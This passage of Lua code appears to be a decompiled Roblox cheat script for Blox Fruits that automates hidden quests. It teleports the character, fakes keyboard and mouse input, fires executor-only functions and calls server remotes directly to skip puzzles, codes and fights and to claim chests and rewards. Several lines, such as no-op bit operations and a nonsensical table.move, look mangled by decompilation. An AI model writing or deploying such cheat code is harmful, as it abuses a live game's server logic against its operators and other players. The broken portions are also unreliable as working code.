					print("[Frozen Defense] HitSent | Part=" .. instance:GetFullName() .. " | Tool=" .. tostring(plr.Character and plr.Character:FindFirstChildOfClass("Tool")))
					return true
				end

				_tp(instance.CFrame * CFrame.new(0, 0, 6))
				return true
			end

			local function fn3(childName)
				local npcs = workspace:FindFirstChild("NPCs")
				local npcs2 = replicated:FindFirstChild("NPCs")
				local v43 = npcs and npcs:FindFirstChild(childName) or npcs2 and npcs2:FindFirstChild(childName)

				if not v43 then
					local NPCManager = require(replicated.NPCManager)
					local npcsByName = NPCManager.getNPCsByName(childName)
					local selected = npcsByName and npcsByName[1]

					if not selected then
						return selected
					end

					local modelState = selected._modelState

					if not modelState then
						return modelState
					end

					return selected._modelState._instance
				end

				return v43
			end

			local fn69
			fn69 = fn3

			local function fn4(p, internalName, p2): boolean
				local v43 = if p2 then not p2 else fn69(p)

				if not (v43 or p2) then
					return false
				end

				local v44 = replicated.Modules.Net["RF/BonusMomentsGuide"]:InvokeServer("GetRewardTracker")
				local target = v44 and v44.Options and v44.Options.Target

				if typeof(target) == "Vector3" and not ((target - (p2 or v43:GetPivot().Position)).Magnitude > 15) then
					v390(CFrame.new(target), internalName)
					return true
				end

				return false
			end

			local fn70
			fn70 = fn3
			local fn71
			fn71 = fn4
			local fn72
			fn72 = fn3
			local fn73
			fn73 = fn3
			return {
				FindHiddenNpc = fn3,
				FindHiddenHitPart = fn,
				HitHiddenPart = fn2,
				ClaimHiddenNpcReward = fn4,
				DoTyrantAwakens = function()
					if not v389("Tyrant", CFrame.new(-7866.13, 5576.43, -546.75)) then
						return true
					end

					local theTyrantAwakens = v381.GetLoadedMoments()["The Tyrant Awakens"]

					if not theTyrantAwakens then
						return false
					end

					if not theTyrantAwakens.Active then
						return false, "Inactive"
					end

					local skyArea2 = workspace.Map:FindFirstChild("SkyArea2")
					local tyrantClouds = skyArea2 and skyArea2:FindFirstChild("TyrantClouds")
					local v43 = tyrantClouds and v387.Handlers.FindHiddenHitPart(tyrantClouds, nil, nil, true)

					if not v43 then
						return true, "WaitingAwakenedBoss"
					end

					return v387.Handlers.HitHiddenPart(v43), "BreakCloud=" .. v43:GetFullName()
				end,
				DoEchoesThroughClouds = function()
					if not v389("Echoes", CFrame.new(-7389.5, 5605, 339)) then
						return true
					end

					local echoesThroughtheClouds = v381.GetLoadedMoments()["Echoes Through the Clouds"]

					if not echoesThroughtheClouds then
						return false
					end

					if not echoesThroughtheClouds.Active then
						return true
					end

					if v387["Echoes Through the Clouds"].finishing then
						return true, "WaitingAwakenedBoss"
					end

					local skyArea2 = workspace.Map:FindFirstChild("SkyArea2")
					local goldenBell = skyArea2 and skyArea2:FindFirstChild("Golden Bell")
					local bell = goldenBell
						and (goldenBell:FindFirstChild("Bell", true) or goldenBell:FindFirstChildWhichIsA("BasePart", true))

					if not bell then
						return false
					end

					if not bell:IsA("BasePart") then
						return false
					end

					local v43 = v15()
					_tp(bell.CFrame * CFrame.new(0, 2, 7))

					if not v43 then
						return true
					end

					if (v43.Position - bell.Position).Magnitude > 10 then
						return true
					end

					local echoesThroughtheClouds2 = v387["Echoes Through the Clouds"]
					local round = echoesThroughtheClouds2.round

					if
						round
						and type(round.start) == "number"
						and type(round.beat) == "number"
						and workspace:GetServerTimeNow() < round.start + #round.notes * round.beat
					then
						for i, note in ipairs(round.notes) do
							if not _G.AutoHiddenQuest or echoesThroughtheClouds2.round ~= round then
								break
							end

							local v44 = round.start + (i - 1) * round.beat

							if workspace:GetServerTimeNow() > v44 + round.good then
								continue
							end

							local v45 = tostring(note)
							weaponSc(v45 == "Fruit" and "Blox Fruit" or v45)

							while
								_G.AutoHiddenQuest
								and echoesThroughtheClouds2.round == round
								and workspace:GetServerTimeNow() < v44
							do
								_tp(bell.CFrame * CFrame.new(0, 2, 7))
								task.wait()
							end

							if not _G.AutoHiddenQuest or echoesThroughtheClouds2.round ~= round then
								break
							end

							if v45 == "Fruit" then
								vim1:SendKeyEvent(true, Enum.KeyCode.Z, false, game)
								vim1:SendKeyEvent(false, Enum.KeyCode.Z, false, game)
							elseif v45 == "Gun" then
								local currentCamera = workspace.CurrentCamera
								local cameraType = currentCamera.CameraType
								local cframe = currentCamera.CFrame
								currentCamera.CameraType = Enum.CameraType.Scriptable
								currentCamera.CFrame = CFrame.lookAt(currentCamera.CFrame.Position, bell.Position)
								RunSer.RenderStepped:Wait()
								local worldToScreenPoint = currentCamera:WorldToScreenPoint(bell.Position)
								vim1:SendMouseMoveEvent(worldToScreenPoint.X, worldToScreenPoint.Y, game)
								vim1:SendMouseButtonEvent(worldToScreenPoint.X, worldToScreenPoint.Y, 0, true, game, 1)
								vim1:SendMouseButtonEvent(worldToScreenPoint.X, worldToScreenPoint.Y, 0, false, game, 1)
								currentCamera.CameraType = cameraType
								currentCamera.CFrame = cframe
							else
								replicated.Modules.Net["RE/RegisterAttack"]:FireServer(0.3)
								Net:RemoteEvent("RegisterHit", true):FireServer(bell)
							end

							while
								_G.AutoHiddenQuest
								and echoesThroughtheClouds2.round == round
								and round.hit ~= i
								and workspace:GetServerTimeNow() < v44 + round.good
							do
								_tp(bell.CFrame * CFrame.new(0, 2, 7))
								task.wait()
							end
						end

						if echoesThroughtheClouds2.round ~= round then
							return true, "RoundChanged"
						end

						echoesThroughtheClouds2.round = nil
						echoesThroughtheClouds2.quiet = tick() + 6
					elseif
						not (tick() < (echoesThroughtheClouds2.quiet or 0))
						and not (tick() - (echoesThroughtheClouds2.listen or 0) < 12)
					then
						return fn2(bell)
					end

					return true
				end,
				DoCrowdFavorite = function()
					if not v389("Crowd", CFrame.new(-1345.07, 12.48, -2916.7)) then
						return true
					end

					if not fn4("Colosseum Quest Giver", "ColosseumQuest") then
						local crowdFavorite = v387["Crowd Favorite"]
						local target = crowdFavorite.target and crowdFavorite.target.Parent and crowdFavorite.target
							or workspace:FindFirstChild("Ring")
						local v43 = target and fn(target)

						if not v43 then
							local crowdFavorite2 = v381.GetLoadedMoments()["Crowd Favorite"]

							if not crowdFavorite2 then
								return crowdFavorite.active == true
							end

							local active = crowdFavorite2.Active == true

							if not active then
								return crowdFavorite.active == true
							end

							return active
						end

						return fn2(v43)
					end

					return true
				end,
				DoTempleIntel = function()
					local v43 = fn70("Sky Quest Giver 2")

					if not v43 then
						_tp(CFrame.new(-7389.5, 5605, 339))
						return true
					end

					local templeIntel = v387["Temple Intel"]
					local v44 = v43:GetPivot() * CFrame.new(0, 1.5, 4)
					local v45 = v15()
					local templeIntel2, stage, v47, v48

					if templeIntel.stage == 1 then
						templeIntel2 = v381.GetLoadedMoments()["Temple Intel"]

						if not templeIntel2 then
							return false
						end

						stage = templeIntel.stage

						if stage ~= 1 then
							stage = templeIntel2:InvokeServer("QuestState")

							if type(stage) ~= "number" then
								return false
							end

							templeIntel.stage = stage
						end

						if stage == 3 then
							return true
						end

						if stage == 0 or stage == 2 then
							v47 = stage // 8
							bit32.band(v47, 16383)
							v43:GetPivot()
						else
							v44 = CFrame.new(-7389.5, 5605, 339)
							v48 = v15()

							if v48 and not ((v48.Position - v44.Position).Magnitude > 10) then
								if not templeIntel.solved then
									templeIntel2:FireServer("Solved")
									return true
								end

								if templeIntel2:InvokeServer("TakeIntel") ~= true then
									return true
								end

								templeIntel.stage = 2
								return true
							end

							_tp(v44)
							return true
						end
					else
						if v45 then
							if (v45.Position - v44.Position).Magnitude > 8 then
								_tp(v44)
								return true
							end

							templeIntel2 = v381.GetLoadedMoments()["Temple Intel"]

							if not templeIntel2 then
								return false
							end

							stage = templeIntel.stage

							if stage ~= 1 then
								stage = templeIntel2:InvokeServer("QuestState")

								if type(stage) ~= "number" then
									return false
								end

								templeIntel.stage = stage
							end

							if stage == 3 then
								return true
							end

							if stage == 0 or stage == 2 then
								v47 = stage // 8
								bit32.band(v47, 16383)
								v43:GetPivot()
								return
							end

							v44 = CFrame.new(-7389.5, 5605, 339)
							v48 = v15()

							if v48 and not ((v48.Position - v44.Position).Magnitude > 10) then
								if not templeIntel.solved then
									templeIntel2:FireServer("Solved")
									return true
								end

								if templeIntel2:InvokeServer("TakeIntel") ~= true then
									return true
								end

								templeIntel.stage = 2
								return true
							end
						end

						_tp(v44)
						return true
					end
				end,
				DoUnexpectedGuest = function(): boolean
					if not v389("Unexpected Guest", CFrame.new(-5406.31, 410.73, -696.42)) then
						return true
					end

					if fn71("Sky Adventurer", "SkyQuest") then
						return true
					end

					local unexpectedGuest = v381.GetLoadedMoments()["Unexpected Guest"]
					local sky = workspace.Map:FindFirstChild("Sky")
					local skyCastle = sky and sky:FindFirstChild("SkyCastle")

					if not skyCastle then
						return false
					end

					local secretDoor = skyCastle:FindFirstChild("SecretDoor")
					local part = secretDoor and secretDoor:FindFirstChild("Part")
					local proximityPrompt = part and part:FindFirstChild("ProximityPrompt")

					if proximityPrompt and proximityPrompt.Enabled then
						local v43 = v15()

						if v43 and not ((v43.Position - part.Position).Magnitude > 10) then
							fireproximityprompt(proximityPrompt)
							return true
						end

						_tp(part.CFrame * CFrame.new(0, 0, 4))
						return true
					else
						if not unexpectedGuest then
							return false
						end

						if not unexpectedGuest.Active then
							return false
						end

						if skipHiddenDialogue() then
							return true
						end

						local skyInterior = skyCastle:FindFirstChild("SkyInterior")
						local vault = skyInterior and skyInterior:FindFirstChild("Vault")
						local unexpectedGuest2 = v387["Unexpected Guest"]
						local angelicVaultChest = workspace:FindFirstChild("AngelicVaultChest")
						local pivot, v43, v44

						if unexpectedGuest2.vaultOpened then
							if angelicVaultChest then
								pivot = angelicVaultChest:GetPivot() or vault and vault:GetPivot()
							else
								pivot = vault and vault:GetPivot()
							end

							if not pivot then
								return false
							end

							v43 = v15()

							if v43 then
								v44 = (v43.Position - pivot.Position).Magnitude > 10
							else
								v44 = not v43
							end

							if not v44 then
								unexpectedGuest:InvokeServer("TakeChest")
								return true
							end

							_tp(pivot * CFrame.new(0, 3, 5))
							return true
						elseif angelicVaultChest then
							pivot = angelicVaultChest:GetPivot() or vault and vault:GetPivot()

							if not pivot then
								return false
							end

							v43 = v15()

							if v43 then
								v44 = (v43.Position - pivot.Position).Magnitude > 10
							else
								v44 = not v43
							end

							if not v44 then
								unexpectedGuest:InvokeServer("TakeChest")
								return true
							end

							_tp(pivot * CFrame.new(0, 3, 5))
							return true
						else
							local position = skyCastle:GetPivot().Position

							for _, child in ipairs(Enemies:GetChildren()) do
								local humanoidRootPart = child:FindFirstChild("HumanoidRootPart")
								local v45 = humanoidRootPart and v6.Alive(child)

								if v45 then
									local localEnemy = child:GetAttribute("LocalEnemy")

									if localEnemy then
										v45 = child:GetAttribute("LocalEnemy") == plr.Name
									else
										v45 = not localEnemy
									end
								end

								if v45 and (humanoidRootPart.Position - position).Magnitude < 350 then
									v6.Kill(child, true, humanoidRootPart.CFrame)
									return true
								end
							end

							if unexpectedGuest2.code and unexpectedGuest2.ambushCleared and vault then
								local pivot2 = vault:GetPivot()
								local v45 = v15()

								if not v45 then
									_tp(pivot2 * CFrame.new(0, 3, 6))
									return true
								end

								if not ((v45.Position - pivot2.Position).Magnitude > 12) then
									unexpectedGuest:InvokeServer("VaultCodes")
									unexpectedGuest:InvokeServer("TryCode", unexpectedGuest2.code)
									return true
								end

								_tp(pivot2 * CFrame.new(0, 3, 6))
								return true
							else
								local letter = skyInterior and skyInterior:FindFirstChild("Letter")

								if letter and not unexpectedGuest2.code then
									if not letter:IsA("BasePart") then
										letter = letter:FindFirstChildWhichIsA("BasePart", true)
									end

									if not letter then
										return false
									end

									local v45 = v15()

									if v45 and not ((v45.Position - letter.Position).Magnitude > 8) then
										local code = unexpectedGuest:InvokeServer("ReadLetter")

										if type(code) ~= "string" then
											return true
										end

										unexpectedGuest2.code = code
										return true
									end

									_tp(letter.CFrame * CFrame.new(0, 3, 3))
									return true
								end

								if unexpectedGuest2.code and not unexpectedGuest2.guards then
									unexpectedGuest:FireServer("CutsceneDone")
									unexpectedGuest:FireServer("GuardsOut")
									return true
								end

								_tp(skyCastle:GetPivot() * CFrame.new(0, 20, 0))
								return true
							end
						end
					end
				end,
				DoClownsJewels = function()
					if not v389("Clown Jewels", CFrame.new(-4819.27, 937.47, -1159.03)) then
						return true
					end

					if fn4("Sky Adventurer", "SkyQuest") then
						return true
					end

					local theClownsJewels = v381.GetLoadedMoments()["The Clown's Jewels"]

					if not theClownsJewels then
						return false
					end

					local theClownsJewels2 = v387["The Clown's Jewels"]

					if theClownsJewels2.ready then
						v15()
						return
					end

					for _, v43 in ipairs(CollectionService:GetTagged("ClownJewelsGuard")) do
						local humanoidRootPart = v43:FindFirstChild("HumanoidRootPart")

						if v43:GetAttribute("LocalEnemy") == plr.Name and humanoidRootPart and v6.Alive(v43) then
							v6.Kill(v43, true, humanoidRootPart.CFrame)
							return true
						end
					end

					local clownJewelsLockedChest = workspace:FindFirstChild("ClownJewelsLockedChest")
						or workspace:FindFirstChild("ClownJewelsChest")

					if clownJewelsLockedChest then
						theClownsJewels2.chest = clownJewelsLockedChest:GetPivot().Position
					end

					if theClownsJewels2.chest then
						local v43 = v15()

						if not v43 then
							_tp(CFrame.new(theClownsJewels2.chest + Vector3.new(0, 3, 6)))
							return true
						end

						if (v43.Position - theClownsJewels2.chest).Magnitude > 12 then
							_tp(CFrame.new(theClownsJewels2.chest + Vector3.new(0, 3, 6)))
							return true
						end

						if clownJewelsLockedChest then
							theClownsJewels2.missing = nil

							if not (tick() - (theClownsJewels2.provoked or 0) > 15) then
								return true
							end

							theClownsJewels2.provoked = tick()
							theClownsJewels:FireServer("Provoke")
							task.wait(1)
							theClownsJewels:FireServer("BeginFight")
						else
							theClownsJewels2.missing = theClownsJewels2.missing or tick()

							if not (tick() - theClownsJewels2.missing > 8) then
								return true
							end

							theClownsJewels2.chest = nil
							theClownsJewels2.provoked = nil
							theClownsJewels2.missing = nil
						end

						return true
					else
						if not theClownsJewels.Active then
							return false
						end

						local worldOrigin = workspace:FindFirstChild("_WorldOrigin")
						local persistentParts = worldOrigin and worldOrigin:FindFirstChild("PersistentParts")
						local clownJewelsClouds = persistentParts
							and persistentParts:FindFirstChild("ClownJewelsClouds")
						local v43 = clownJewelsClouds and fn(clownJewelsClouds)

						if not v43 then
							return false
						end

						weaponSc("Melee")
						local v44 = v15()

						if not v44 or (v44.Position - v43.Position).Magnitude > 12 then
							local v45 = 20
							local v46 = 1
							local total = 1
							local v47

							repeat
								if not _G.AutoHiddenQuest then
									return true
								end

								if not v43.Parent then
									return true
								end

								if not theClownsJewels.Active then
									return true
								end

								if theClownsJewels2.chest then
									return true
								end

								_tp(v43.CFrame * CFrame.new(0, 0, 6))
								task.wait(0.1)
								v47 = v15()

								if v47 and (v47.Position - v43.Position).Magnitude <= 12 then
									break
								end

								total += v46
							until not (total <= v45)

							if not v47 then
								return true
							end

							if (v47.Position - v43.Position).Magnitude > 12 then
								return true
							end
						end

						task.wait(0.2)
						local halfViewportSize = workspace.CurrentCamera.ViewportSize / 2
						vim1:SendMouseButtonEvent(halfViewportSize.X, halfViewportSize.Y, 0, true, game, 1)
						vim1:SendMouseButtonEvent(halfViewportSize.X, halfViewportSize.Y, 0, false, game, 1)
						return true
					end
				end,
				DoEarlyAccess = function()
					if not v389("Early Access", CFrame.new(-1044.5, 26, 1683)) then
						return true
					end

					local earlyAccess = v381.GetLoadedMoments()["Early Access"]

					if not earlyAccess then
						return false
					end

					local v43 = tonumber(earlyAccess:InvokeServer("GetState"))

					if v43 then
						local earlyAccess2 = v387["Early Access"]

						local function fn5(position, ...)
							local v44 = v15()

							if not v44 then
								_tp(CFrame.new(position))
							elseif (v44.Position - position).Magnitude > 8 then
								_tp(CFrame.new(position))
							else
								for _, v45 in ipairs({ ... }) do
									earlyAccess:InvokeServer(v45)
									task.wait(0.5)
								end
							end
						end

						if v43 == 0 then
							local v44 = v43 // 8
							bit32.band(v44, 16383)
							earlyAccess:InvokeServer("IsAvailable")
						elseif v43 == 1 then
							local worldOrigin = workspace:FindFirstChild("_WorldOrigin")
							local earlyAccessBonusMomentAssets = worldOrigin
								and worldOrigin:FindFirstChild("EarlyAccessBonusMomentAssets")
							local keySpot = earlyAccessBonusMomentAssets
								and earlyAccessBonusMomentAssets:FindFirstChild("KeySpot")

							if not keySpot then
								fn5(Vector3.new(-1052, 13, 1781), "CollectKey")
								return true
							end

							local v44 = keySpot.Position + Vector3.new(0, 3, 0)

							if not v44 then
								fn5(Vector3.new(-1052, 13, 1781), "CollectKey")
								return true
							end

							fn5(v44, "CollectKey")
							return true
						else
							if v43 == 2 then
								fn5(Vector3.new(-1091.800048828125, 14, 1806), "InteractMansionDoor")
								return true
							end

							if v43 == 3 then
								earlyAccess2.infiltrationAt = earlyAccess2.infiltrationAt or tick()

								if not (tick() - earlyAccess2.infiltrationAt >= 9) then
									return true
								end

								earlyAccess:InvokeServer("FinishInfiltration")
								earlyAccess2.infiltrationAt = nil
								return true
							elseif v43 == 4 then
								local v44 = fn72("robotmega superfan")

								if not v44 then
									fn5(Vector3.new(-1044.5, 26, 1683), "InteractQuestGiver", "ClaimReward")
									return true
								end

								local v45 = v44:GetPivot().Position + Vector3.new(0, 1.5, 3)

								if not v45 then
									fn5(Vector3.new(-1044.5, 26, 1683), "InteractQuestGiver", "ClaimReward")
									return true
								end

								fn5(v45, "InteractQuestGiver", "ClaimReward")
								return true
							else
								if v43 ~= 5 then
									return false
								end

								return "Completed"
							end
						end
					else
						local _earlyAccess = v387["Early Access"]

						local function fn5(position, ...)
							local v44 = v15()

							if not v44 then
								_tp(CFrame.new(position))
							elseif (v44.Position - position).Magnitude > 8 then
								_tp(CFrame.new(position))
							else
								for _, v45 in ipairs({ ... }) do
									earlyAccess:InvokeServer(v45)
									task.wait(0.5)
								end
							end
						end

						if earlyAccess:InvokeServer("IsAvailable") ~= true then
							return false
						end

						local v44 = fn72("robotmega superfan")

						if not v44 then
							fn5(Vector3.new(-1044.5, 26, 1683), "InteractQuestGiver", "AcceptQuest")
							return true
						end

						local v45 = v44:GetPivot().Position + Vector3.new(0, 1.5, 3)

						if not v45 then
							fn5(Vector3.new(-1044.5, 26, 1683), "InteractQuestGiver", "AcceptQuest")
							return true
						end

						fn5(v45, "InteractQuestGiver", "AcceptQuest")
						return true
					end
				end,
				DoLookout = function()
					local v43 = fn73("Experienced Captain")

					if not v43 then
						_tp(CFrame.new(-703.17, 9.55, 1575.19))
						return true
					end

					if not v389("Lookout", v43:GetPivot()) then
						return true
					end

					local lookout = v381.GetLoadedMoments().Lookout

					if not lookout then
						return false
					end

					local v44 = lookout:InvokeServer("GetProgress")

					if type(v44) ~= "table" then
						return false
					end

					if not v44.Unlocked then
						local secondsRemaining = tonumber(v44.SecondsRemaining)

						if secondsRemaining and secondsRemaining > 0 then
							return false, nil, tonumber(v44.SecondsRemaining)
						end
					end

					local v45 = v43:GetPivot().Position + Vector3.new(0, 1.5, 4)
					local v46 = v15()

					if not v46 then
						_tp(CFrame.new(v45))
						return true
					end

					if not ((v46.Position - v45).Magnitude > 10) then
						if not v44.Unlocked then
							lookout:InvokeServer("AdvanceIntroduction")
							return true
						end

						local v47 = lookout:InvokeServer("StartAttempt")

						if type(v47) ~= "table" then
							return false
						end

						if type(v47.Token) ~= "string" then
							return false
						end

						if type(v47.Manifest) ~= "table" then
							return false
						end

						while _G.AutoHiddenQuest do
							if type(v47) ~= "table" then
								return false
							end

							if type(v47.Token) ~= "string" then
								return false
							end

							local lastTime = tick()
							local v48

							repeat
								v48 = lookout:InvokeServer("ObservationFinished", v47.Token)

								if type(v48) ~= "table" then
									break
								end

								if v48.Ready == false then
									task.wait(math.clamp(tonumber(v48.RetryAfter) or 1, 0.2, 5))
								end
							until v48.Ready ~= false or tick() - lastTime > 120 or not _G.AutoHiddenQuest

							if type(v48) ~= "table" then
								lookout:InvokeServer("AbortAttempt", v47.Token)
								return false
							end

							if v48.Ready == false then
								lookout:InvokeServer("AbortAttempt", v47.Token)
								return false
							end

							local count = 0

							for _, v49 in ipairs(v47.Manifest) do
								if v49.Boat == v48.TargetBoat and v49.FlagColor == v48.TargetFlagColor then
									count += 1
								end
							end

							local v49 = lookout:InvokeServer("SubmitAnswer", v47.Token, count)

							if type(v49) ~= "table" then
								return false
							end

							if v49.Correct == true then
								if type(v49.NextRound) == "table" and type(v49.NextRound.Token) == "string" then
									v47 = v49.NextRound
									task.wait(1.25)
								else
									if type(v49.FinaleToken) == "string" then
										lookout:InvokeServer("FinishFinale", v49.FinaleToken)
									end

									local lastTime2 = tick()

									while _G.AutoHiddenQuest and tick() - lastTime2 < 30 do
										local v50 = replicated.Modules.Net["RF/BonusMomentsGuide"]:InvokeServer("GetRewardTracker")
										local target = v50 and v50.Options and v50.Options.Target

										if
											typeof(target) == "Vector3"
											and (target - v43:GetPivot().Position).Magnitude <= 15
										then
											break
										end

										task.wait(0.5)
									end

									if not _G.AutoHiddenQuest then
										return false, "StoppedOrRewardTrackerTimeout"
									end

									if not (tick() - lastTime2 >= 30) then
										while _G.AutoHiddenQuest do
											if v390(v43:GetPivot(), "TravelDressrosa") then
												return true
											end

											task.wait(0.5)
										end

										return true
									end

									return false, "StoppedOrRewardTrackerTimeout"
								end
							else
								if type(v49.FinaleToken) ~= "string" then
									return false
								end

								lookout:InvokeServer("FinishFinale", v49.FinaleToken)
								return false
							end
						end

						return false
					end

					_tp(CFrame.new(v45))
					return true
				end,
				DoXMarksTheSpot = function()
					if not v389("X Marks", CFrame.new(-703.17, 9.55, 1575.19)) then
						return true
					end

					local xMarksTheSpot = v381.GetLoadedMoments()["X Marks The Spot"]
					local n = xMarksTheSpot.n
					xMarksTheSpot.n = 28 + n - 1
					table.move(xMarksTheSpot, 1, n, 28, xMarksTheSpot)
				end,
			}
		end)()
		Players = {
			path = "Sea1/Colosseum/Legendary Creator Statues",
			point = Vector3.new(-1345.0699462890625, 12.479999542236328, -2916.699951171875),
		}
	end
end
